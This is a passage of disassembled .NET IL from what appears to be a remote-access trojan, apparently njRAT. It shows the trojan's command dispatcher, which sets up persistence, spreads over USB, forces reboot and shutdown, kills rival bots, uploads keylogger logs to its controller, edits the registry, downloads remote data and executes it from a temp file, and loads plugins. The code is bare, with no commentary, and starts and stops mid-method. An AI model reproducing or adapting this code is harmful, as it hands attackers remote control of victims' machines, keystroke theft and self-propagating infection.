      IL_010a:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_010f:  brfalse    IL_0195

      IL_0114:  br         IL_027d

      IL_0119:  ldloc.2
      IL_011a:  ldstr      "ll"
      IL_011f:  ldc.i4.0
      IL_0120:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0125:  brfalse.s  IL_01a1

      IL_0127:  br         IL_027d

      IL_012c:  ldloc.2
      IL_012d:  ldstr      "kl"
      IL_0132:  ldc.i4.0
      IL_0133:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0138:  brfalse.s  IL_01ad

      IL_013a:  br         IL_027d

      IL_013f:  ldloc.2
      IL_0140:  ldstr      "prof"
      IL_0145:  ldc.i4.0
      IL_0146:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_014b:  brfalse    IL_01d7

      IL_0150:  br         IL_027d

      IL_0155:  nop
      IL_0156:  call       void Persistence::Startup()
      IL_015b:  nop
      IL_015c:  br         IL_027d

      IL_0161:  nop
      IL_0162:  call       void spredusb::Start()
      IL_0167:  nop
      IL_0168:  br         IL_027d

      IL_016d:  nop
      IL_016e:  ldstr      "shutdown -r -t 00 -f"
      IL_0173:  ldc.i4.0
      IL_0174:  ldc.i4.0
      IL_0175:  ldc.i4.m1
      IL_0176:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Shell(string,
                                                                                                 valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.AppWinStyle,
                                                                                                 bool,
                                                                                                 int32)
      IL_017b:  pop
      IL_017c:  br         IL_027d

      IL_0181:  nop
      IL_0182:  ldstr      "shutdown -s -t 00 -f"
      IL_0187:  ldc.i4.0
      IL_0188:  ldc.i4.0
      IL_0189:  ldc.i4.m1
      IL_018a:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Shell(string,
                                                                                                 valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.AppWinStyle,
                                                                                                 bool,
                                                                                                 int32)
      IL_018f:  pop
      IL_0190:  br         IL_027d

      IL_0195:  nop
      IL_0196:  call       void BotKillers::RunStandardBotKiller()
      IL_019b:  nop
      IL_019c:  br         IL_027d

      IL_01a1:  nop
      IL_01a2:  ldc.i4.0
      IL_01a3:  stsfld     bool j.OK::Cn
      IL_01a8:  leave      IL_0f04

      IL_01ad:  nop
      IL_01ae:  ldstr      "kl"
      IL_01b3:  ldsfld     string j.OK::Y
      IL_01b8:  ldsfld     class j.kl j.OK::kq
      IL_01bd:  ldflda     string j.kl::Logs
      IL_01c2:  call       string j.OK::ENB(string&)
      IL_01c7:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_01cc:  call       bool j.OK::Send(string)
      IL_01d1:  pop
      IL_01d2:  leave      IL_0f04

      IL_01d7:  nop
      IL_01d8:  nop
      IL_01d9:  ldloc.0
      IL_01da:  ldc.i4.1
      IL_01db:  ldelem.ref
      IL_01dc:  stloc.s    V_9
      IL_01de:  ldloc.s    V_9
      IL_01e0:  ldstr      "~"
      IL_01e5:  ldc.i4.0
      IL_01e6:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_01eb:  brfalse.s  IL_020d

      IL_01ed:  ldloc.s    V_9
      IL_01ef:  ldstr      "!"
      IL_01f4:  ldc.i4.0
      IL_01f5:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_01fa:  brfalse.s  IL_021d

      IL_01fc:  ldloc.s    V_9
      IL_01fe:  ldstr      "@"
      IL_0203:  ldc.i4.0
      IL_0204:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0209:  brfalse.s  IL_026b

      IL_020b:  br.s       IL_0277

      IL_020d:  nop
      IL_020e:  ldloc.0
      IL_020f:  ldc.i4.2
      IL_0210:  ldelem.ref
      IL_0211:  ldloc.0
      IL_0212:  ldc.i4.3
      IL_0213:  ldelem.ref
      IL_0214:  ldc.i4.1
      IL_0215:  call       bool j.OK::STV(string,
                                          object,
                                          valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_021a:  pop
      IL_021b:  br.s       IL_0277

      IL_021d:  nop
      IL_021e:  ldloc.0
      IL_021f:  ldc.i4.2
      IL_0220:  ldelem.ref
      IL_0221:  ldloc.0
      IL_0222:  ldc.i4.3
      IL_0223:  ldelem.ref
      IL_0224:  ldc.i4.1
      IL_0225:  call       bool j.OK::STV(string,
                                          object,
                                          valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_022a:  pop
      IL_022b:  ldstr      "getvalue"
      IL_0230:  ldsfld     string j.OK::Y
      IL_0235:  ldloc.0
      IL_0236:  ldc.i4.1
      IL_0237:  ldelem.ref
      IL_0238:  ldsfld     string j.OK::Y
      IL_023d:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_0242:  ldloc.0
      IL_0243:  ldc.i4.1
      IL_0244:  ldelem.ref
      IL_0245:  ldstr      ""
      IL_024a:  call       object j.OK::GTV(string,
                                            object)
      IL_024f:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0254:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::ConcatenateObject(object,
                                                                                                                             object)
      IL_0259:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_025e:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
      IL_0263:  call       bool j.OK::Send(string)
      IL_0268:  pop
      IL_0269:  br.s       IL_0277

      IL_026b:  nop
      IL_026c:  ldloc.0
      IL_026d:  ldc.i4.2
      IL_026e:  ldelem.ref
      IL_026f:  call       void j.OK::DLV(string)
      IL_0274:  nop
      IL_0275:  br.s       IL_0277

      IL_0277:  nop
      IL_0278:  leave      IL_0f04

      IL_027d:  nop
      IL_027e:  ldloc.2
      IL_027f:  ldstr      "rn"
      IL_0284:  ldc.i4.0
      IL_0285:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_028a:  ldc.i4.0
      IL_028b:  cgt.un
      IL_028d:  stloc.s    V_10
      IL_028f:  ldloc.s    V_10
      IL_0291:  brfalse.s  IL_0298

      IL_0293:  br         IL_0442

      IL_0298:  nop
      IL_0299:  ldloc.0
      IL_029a:  ldc.i4.2
      IL_029b:  ldelem.ref
      IL_029c:  ldc.i4.0
      IL_029d:  callvirt   instance char [mscorlib]System.String::get_Chars(int32)
      IL_02a2:  ldc.i4.s   31
      IL_02a4:  ceq
      IL_02a6:  stloc.s    V_11
      IL_02a8:  ldloc.s    V_11
      IL_02aa:  brfalse    IL_0340

      .try
      {
        IL_02af:  nop
        IL_02b0:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
        IL_02b5:  stloc.s    'stream'
        IL_02b7:  ldloc.0
        IL_02b8:  ldc.i4.0
        IL_02b9:  ldelem.ref
        IL_02ba:  ldsfld     string j.OK::Y
        IL_02bf:  ldloc.0
        IL_02c0:  ldc.i4.1
        IL_02c1:  ldelem.ref
        IL_02c2:  ldsfld     string j.OK::Y
        IL_02c7:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string,
                                                                    string)
        IL_02cc:  callvirt   instance int32 [mscorlib]System.String::get_Length()
        IL_02d1:  stloc.s    length
        IL_02d3:  ldloc.s    'stream'
        IL_02d5:  ldarg.0
        IL_02d6:  ldloc.s    length
        IL_02d8:  ldarg.0
        IL_02d9:  ldlen
        IL_02da:  conv.i4
        IL_02db:  ldloc.s    length
        IL_02dd:  sub.ovf
        IL_02de:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                   int32,
                                                                                   int32)
        IL_02e3:  nop
        IL_02e4:  ldloc.s    'stream'
        IL_02e6:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
        IL_02eb:  call       uint8[] j.OK::ZIP(uint8[])
        IL_02f0:  stloc.1
        IL_02f1:  leave      IL_039f

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_02f6:  dup
        IL_02f7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_02fc:  stloc.s    exception1
        IL_02fe:  nop
        IL_02ff:  ldloc.s    exception1
        IL_0301:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0306:  nop
        IL_0307:  ldloc.s    exception1
        IL_0309:  stloc.s    exception
        IL_030b:  ldstr      "MSG"
        IL_0310:  ldsfld     string j.OK::Y
        IL_0315:  ldstr      "Execute ERROR"
        IL_031a:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_031f:  call       bool j.OK::Send(string)
        IL_0324:  pop
        IL_0325:  ldstr      "bla"
        IL_032a:  call       bool j.OK::Send(string)
        IL_032f:  pop
        IL_0330:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0335:  nop
        IL_0336:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_033b:  leave      IL_0f04

      }  // end handler
      IL_0340:  nop
      IL_0341:  newobj     instance void [System]System.Net.WebClient::.ctor()
      IL_0346:  stloc.3
      .try
      {
        IL_0347:  nop
        IL_0348:  ldloc.3
        IL_0349:  ldloc.0
        IL_034a:  ldc.i4.2
        IL_034b:  ldelem.ref
        IL_034c:  callvirt   instance uint8[] [System]System.Net.WebClient::DownloadData(string)
        IL_0351:  stloc.1
        IL_0352:  leave.s    IL_039e

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0354:  dup
        IL_0355:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_035a:  stloc.s    exception10
        IL_035c:  nop
        IL_035d:  ldloc.s    exception10
        IL_035f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0364:  nop
        IL_0365:  ldloc.s    exception10
        IL_0367:  stloc.s    exception2
        IL_0369:  ldstr      "MSG"
        IL_036e:  ldsfld     string j.OK::Y
        IL_0373:  ldstr      "Download ERROR"
        IL_0378:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_037d:  call       bool j.OK::Send(string)
        IL_0382:  pop
        IL_0383:  ldstr      "bla"
        IL_0388:  call       bool j.OK::Send(string)
        IL_038d:  pop
        IL_038e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0393:  nop
        IL_0394:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0399:  leave      IL_0f04

      }  // end handler
      IL_039e:  nop
      IL_039f:  nop
      IL_03a0:  ldstr      "bla"
      IL_03a5:  call       bool j.OK::Send(string)
      IL_03aa:  pop
      IL_03ab:  call       string [mscorlib]System.IO.Path::GetTempFileName()
      IL_03b0:  ldstr      "."
      IL_03b5:  ldloc.0
      IL_03b6:  ldc.i4.1
      IL_03b7:  ldelem.ref
      IL_03b8:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_03bd:  stloc.s    path
      .try
      {
        IL_03bf:  nop
        IL_03c0:  ldloc.s    path
        IL_03c2:  ldloc.1
        IL_03c3:  call       void [mscorlib]System.IO.File::WriteAllBytes(string,
                                                                          uint8[])
        IL_03c8:  nop
        IL_03c9:  ldloc.s    path
        IL_03cb:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::Start(string)
        IL_03d0:  pop
        IL_03d1:  ldstr      "MSG"
        IL_03d6:  ldsfld     string j.OK::Y
        IL_03db:  ldstr      "Executed As "
        IL_03e0:  ldloc.s    path
        IL_03e2:  newobj     instance void [mscorlib]System.IO.FileInfo::.ctor(string)
        IL_03e7:  callvirt   instance string [mscorlib]System.IO.FileInfo::get_Name()
        IL_03ec:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string,
                                                                    string)
        IL_03f1:  call       bool j.OK::Send(string)
        IL_03f6:  pop
        IL_03f7:  leave      IL_0f04

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_03fc:  dup
        IL_03fd:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0402:  stloc.s    exception11
        IL_0404:  nop
        IL_0405:  ldloc.s    exception11
        IL_0407:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_040c:  nop
        IL_040d:  ldloc.s    exception11
        IL_040f:  stloc.s    exception3
        IL_0411:  ldstr      "MSG"
        IL_0416:  ldsfld     string j.OK::Y
        IL_041b:  ldstr      "Execute ERROR "
        IL_0420:  ldloc.s    exception3
        IL_0422:  callvirt   instance string [mscorlib]System.Exception::get_Message()
        IL_0427:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string,
                                                                    string)
        IL_042c:  call       bool j.OK::Send(string)
        IL_0431:  pop
        IL_0432:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0437:  nop
        IL_0438:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_043d:  leave      IL_0f04

      }  // end handler
      IL_0442:  nop
      IL_0443:  nop
      IL_0444:  ldloc.2
      IL_0445:  ldstr      "inv"
      IL_044a:  ldc.i4.0
      IL_044b:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0450:  brfalse.s  IL_048a

      IL_0452:  ldloc.2
      IL_0453:  ldstr      "ret"
      IL_0458:  ldc.i4.0
      IL_0459:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_045e:  brfalse    IL_06d9

      IL_0463:  ldloc.2
      IL_0464:  ldstr      "CAP"
      IL_0469:  ldc.i4.0
      IL_046a:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_046f:  brfalse    IL_0860

      IL_0474:  ldloc.2
      IL_0475:  ldstr      "un"
      IL_047a:  ldc.i4.0
      IL_047b:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0480:  brfalse    IL_0a23

      IL_0485:  br         IL_0a98

      IL_048a:  nop
      IL_048b:  ldloc.0
      IL_048c:  ldc.i4.1
      IL_048d:  ldelem.ref
      IL_048e:  ldc.i4.0
      IL_048f:  newarr     [mscorlib]System.Byte
      IL_0494:  call       object j.OK::GTV(string,
                                            object)
      IL_0499:  castclass  uint8[]
      IL_049e:  stloc.s    t
      IL_04a0:  ldloc.0
      IL_04a1:  ldc.i4.3
      IL_04a2:  ldelem.ref
      IL_04a3:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_04a8:  ldc.i4.s   10
      IL_04aa:  clt
      IL_04ac:  ldloc.s    t
      IL_04ae:  ldlen
      IL_04af:  conv.i4
      IL_04b0:  ldc.i4.0
      IL_04b1:  ceq
      IL_04b3:  and
      IL_04b4:  stloc.s    V_21
      IL_04b6:  ldloc.s    V_21
      IL_04b8:  brfalse.s  IL_04f8

      IL_04ba:  ldc.i4.5
      IL_04bb:  newarr     [mscorlib]System.String
      IL_04c0:  dup
      IL_04c1:  ldc.i4.0
      IL_04c2:  ldstr      "pl"
      IL_04c7:  stelem.ref
      IL_04c8:  dup
      IL_04c9:  ldc.i4.1
      IL_04ca:  ldsfld     string j.OK::Y
      IL_04cf:  stelem.ref
      IL_04d0:  dup
      IL_04d1:  ldc.i4.2
      IL_04d2:  ldloc.0
      IL_04d3:  ldc.i4.1
      IL_04d4:  ldelem.ref
      IL_04d5:  stelem.ref
      IL_04d6:  dup
      IL_04d7:  ldc.i4.3
      IL_04d8:  ldsfld     string j.OK::Y
      IL_04dd:  stelem.ref
      IL_04de:  dup
      IL_04df:  ldc.i4.4
      IL_04e0:  ldc.i4.1
      IL_04e1:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
      IL_04e6:  stelem.ref
      IL_04e7:  call       string [mscorlib]System.String::Concat(string[])
      IL_04ec:  call       bool j.OK::Send(string)
      IL_04f1:  pop
      IL_04f2:  nop
      IL_04f3:  br         IL_06d4

      IL_04f8:  nop
      IL_04f9:  ldloc.0
      IL_04fa:  ldc.i4.3
      IL_04fb:  ldelem.ref
      IL_04fc:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0501:  ldc.i4.s   10
      IL_0503:  cgt
      IL_0505:  stloc.s    V_23
      IL_0507:  ldloc.s    V_23
      IL_0509:  brfalse.s  IL_057a

      IL_050b:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_0510:  stloc.s    stream2
      IL_0512:  ldc.i4.6
      IL_0513:  newarr     [mscorlib]System.String
      IL_0518:  dup
      IL_0519:  ldc.i4.0
      IL_051a:  ldloc.0
      IL_051b:  ldc.i4.0
      IL_051c:  ldelem.ref
      IL_051d:  stelem.ref
      IL_051e:  dup
      IL_051f:  ldc.i4.1
      IL_0520:  ldsfld     string j.OK::Y
      IL_0525:  stelem.ref
      IL_0526:  dup
      IL_0527:  ldc.i4.2
      IL_0528:  ldloc.0
      IL_0529:  ldc.i4.1
      IL_052a:  ldelem.ref
      IL_052b:  stelem.ref
      IL_052c:  dup
      IL_052d:  ldc.i4.3
      IL_052e:  ldsfld     string j.OK::Y
      IL_0533:  stelem.ref
      IL_0534:  dup
      IL_0535:  ldc.i4.4
      IL_0536:  ldloc.0
      IL_0537:  ldc.i4.2
      IL_0538:  ldelem.ref
      IL_0539:  stelem.ref
      IL_053a:  dup
      IL_053b:  ldc.i4.5
      IL_053c:  ldsfld     string j.OK::Y
      IL_0541:  stelem.ref
      IL_0542:  call       string [mscorlib]System.String::Concat(string[])
      IL_0547:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_054c:  stloc.s    offset
      IL_054e:  ldloc.s    stream2
      IL_0550:  ldarg.0
      IL_0551:  ldloc.s    offset
      IL_0553:  ldarg.0
      IL_0554:  ldlen
      IL_0555:  conv.i4
      IL_0556:  ldloc.s    offset
      IL_0558:  sub.ovf
      IL_0559:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_055e:  nop
      IL_055f:  ldloc.s    stream2
      IL_0561:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_0566:  call       uint8[] j.OK::ZIP(uint8[])
      IL_056b:  stloc.s    t
      IL_056d:  ldloc.0
      IL_056e:  ldc.i4.1
      IL_056f:  ldelem.ref
      IL_0570:  ldloc.s    t
      IL_0572:  ldc.i4.3
      IL_0573:  call       bool j.OK::STV(string,
                                          object,
                                          valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_0578:  pop
      IL_0579:  nop
      IL_057a:  nop
      IL_057b:  ldc.i4.5
      IL_057c:  newarr     [mscorlib]System.String
      IL_0581:  dup
      IL_0582:  ldc.i4.0
      IL_0583:  ldstr      "pl"
      IL_0588:  stelem.ref
      IL_0589:  dup
      IL_058a:  ldc.i4.1
      IL_058b:  ldsfld     string j.OK::Y
      IL_0590:  stelem.ref
      IL_0591:  dup
      IL_0592:  ldc.i4.2
      IL_0593:  ldloc.0
      IL_0594:  ldc.i4.1
      IL_0595:  ldelem.ref
      IL_0596:  stelem.ref
      IL_0597:  dup
      IL_0598:  ldc.i4.3
      IL_0599:  ldsfld     string j.OK::Y
      IL_059e:  stelem.ref
      IL_059f:  dup
      IL_05a0:  ldc.i4.4
      IL_05a1:  ldc.i4.0
      IL_05a2:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
      IL_05a7:  stelem.ref
      IL_05a8:  call       string [mscorlib]System.String::Concat(string[])
      IL_05ad:  call       bool j.OK::Send(string)
      IL_05b2:  pop
      IL_05b3:  ldloc.s    t
      IL_05b5:  ldstr      "A"
      IL_05ba:  call       object j.OK::Plugin(uint8[],
                                               string)
      IL_05bf:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_05c4:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_05c9:  stloc.s    objectValue
      IL_05cb:  ldloc.s    objectValue
      IL_05cd:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_05d2:  ldnull
      IL_05d3:  ldstr      "h"
      IL_05d8:  ldc.i4.1
      IL_05d9:  newarr     [mscorlib]System.Object
      IL_05de:  dup
      IL_05df:  ldc.i4.0
      IL_05e0:  ldsfld     string j.OK::H
      IL_05e5:  stelem.ref
      IL_05e6:  ldnull
      IL_05e7:  ldnull
      IL_05e8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_05ed:  nop
      IL_05ee:  ldloc.s    objectValue
      IL_05f0:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_05f5:  ldnull
      IL_05f6:  ldstr      "p"
      IL_05fb:  ldc.i4.1
      IL_05fc:  newarr     [mscorlib]System.Object
      IL_0601:  dup
      IL_0602:  ldc.i4.0
      IL_0603:  ldsfld     string j.OK::P
      IL_0608:  stelem.ref
      IL_0609:  ldnull
      IL_060a:  ldnull
      IL_060b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_0610:  nop
      IL_0611:  ldloc.s    objectValue
      IL_0613:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0618:  ldnull
      IL_0619:  ldstr      "osk"
      IL_061e:  ldc.i4.1
      IL_061f:  newarr     [mscorlib]System.Object
      IL_0624:  dup
      IL_0625:  ldc.i4.0
      IL_0626:  ldloc.0
      IL_0627:  ldc.i4.2
      IL_0628:  ldelem.ref
      IL_0629:  stelem.ref
      IL_062a:  ldnull
      IL_062b:  ldnull
      IL_062c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_0631:  nop
      IL_0632:  ldloc.s    objectValue
      IL_0634:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0639:  ldnull
      IL_063a:  ldstr      "start"
      IL_063f:  ldc.i4.0
      IL_0640:  newarr     [mscorlib]System.Object
      IL_0645:  ldnull
      IL_0646:  ldnull
      IL_0647:  ldnull
      IL_0648:  ldc.i4.1
      IL_0649:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                         class [mscorlib]System.Type,
                                                                                                                         string,
                                                                                                                         object[],
                                                                                                                         string[],
                                                                                                                         class [mscorlib]System.Type[],
                                                                                                                         bool[],
                                                                                                                         bool)
      IL_064e:  pop
      IL_064f:  br.s       IL_0659

      IL_0651:  ldc.i4.1
      IL_0652:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_0657:  nop
      IL_0658:  nop
      IL_0659:  ldsfld     bool j.OK::Cn
      IL_065e:  ldc.i4.0
      IL_065f:  ceq
      IL_0661:  box        [mscorlib]System.Boolean
      IL_0666:  ldloc.s    objectValue
      IL_0668:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_066d:  ldnull
      IL_066e:  ldstr      "Off"
      IL_0673:  ldc.i4.0
      IL_0674:  newarr     [mscorlib]System.Object
      IL_0679:  ldnull
      IL_067a:  ldnull
      IL_067b:  ldnull
      IL_067c:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateGet(object,
                                                                                                                        class [mscorlib]System.Type,
                                                                                                                        string,
                                                                                                                        object[],
                                                                                                                        string[],
                                                                                                                        class [mscorlib]System.Type[],
                                                                                                                        bool[])
      IL_0681:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0686:  ldc.i4.1
      IL_0687:  box        [mscorlib]System.Boolean
      IL_068c:  ldc.i4.0
      IL_068d:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareObjectEqual(object,
                                                                                                                              object,
                                                                                                                              bool)
      IL_0692:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0697:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::OrObject(object,
                                                                                                                    object)
      IL_069c:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_06a1:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(object)
      IL_06a6:  ldc.i4.0
      IL_06a7:  ceq
      IL_06a9:  stloc.s    V_26
      IL_06ab:  ldloc.s    V_26
      IL_06ad:  brtrue.s   IL_0651

      IL_06af:  ldloc.s    objectValue
      IL_06b1:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_06b6:  ldnull
      IL_06b7:  ldstr      "off"
      IL_06bc:  ldc.i4.1
      IL_06bd:  newarr     [mscorlib]System.Object
      IL_06c2:  dup
      IL_06c3:  ldc.i4.0
      IL_06c4:  ldc.i4.1
      IL_06c5:  box        [mscorlib]System.Boolean
      IL_06ca:  stelem.ref
      IL_06cb:  ldnull
      IL_06cc:  ldnull
      IL_06cd:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_06d2:  nop
      IL_06d3:  nop
      IL_06d4:  leave      IL_0f04

      IL_06d9:  nop
      IL_06da:  ldloc.0
      IL_06db:  ldc.i4.1
      IL_06dc:  ldelem.ref
      IL_06dd:  ldc.i4.0
      IL_06de:  newarr     [mscorlib]System.Byte
      IL_06e3:  call       object j.OK::GTV(string,
                                            object)
      IL_06e8:  castclass  uint8[]
      IL_06ed:  stloc.s    buffer3
      IL_06ef:  ldloc.0
      IL_06f0:  ldc.i4.2
      IL_06f1:  ldelem.ref
      IL_06f2:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_06f7:  ldc.i4.s   10
      IL_06f9:  clt
      IL_06fb:  ldloc.s    buffer3
      IL_06fd:  ldlen
      IL_06fe:  conv.i4
      IL_06ff:  ldc.i4.0
      IL_0700:  ceq
      IL_0702:  and
      IL_0703:  stloc.s    V_28
      IL_0705:  ldloc.s    V_28
      IL_0707:  brfalse.s  IL_0747

      IL_0709:  ldc.i4.5
      IL_070a:  newarr     [mscorlib]System.String
      IL_070f:  dup
      IL_0710:  ldc.i4.0
      IL_0711:  ldstr      "pl"
      IL_0716:  stelem.ref
      IL_0717:  dup
      IL_0718:  ldc.i4.1
      IL_0719:  ldsfld     string j.OK::Y
      IL_071e:  stelem.ref
      IL_071f:  dup
      IL_0720:  ldc.i4.2
      IL_0721:  ldloc.0
      IL_0722:  ldc.i4.1
      IL_0723:  ldelem.ref
      IL_0724:  stelem.ref
      IL_0725:  dup
      IL_0726:  ldc.i4.3
      IL_0727:  ldsfld     string j.OK::Y
      IL_072c:  stelem.ref
      IL_072d:  dup
      IL_072e:  ldc.i4.4
      IL_072f:  ldc.i4.1
      IL_0730:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
      IL_0735:  stelem.ref
      IL_0736:  call       string [mscorlib]System.String::Concat(string[])
      IL_073b:  call       bool j.OK::Send(string)
      IL_0740:  pop
      IL_0741:  nop
      IL_0742:  br         IL_085b

      IL_0747:  nop
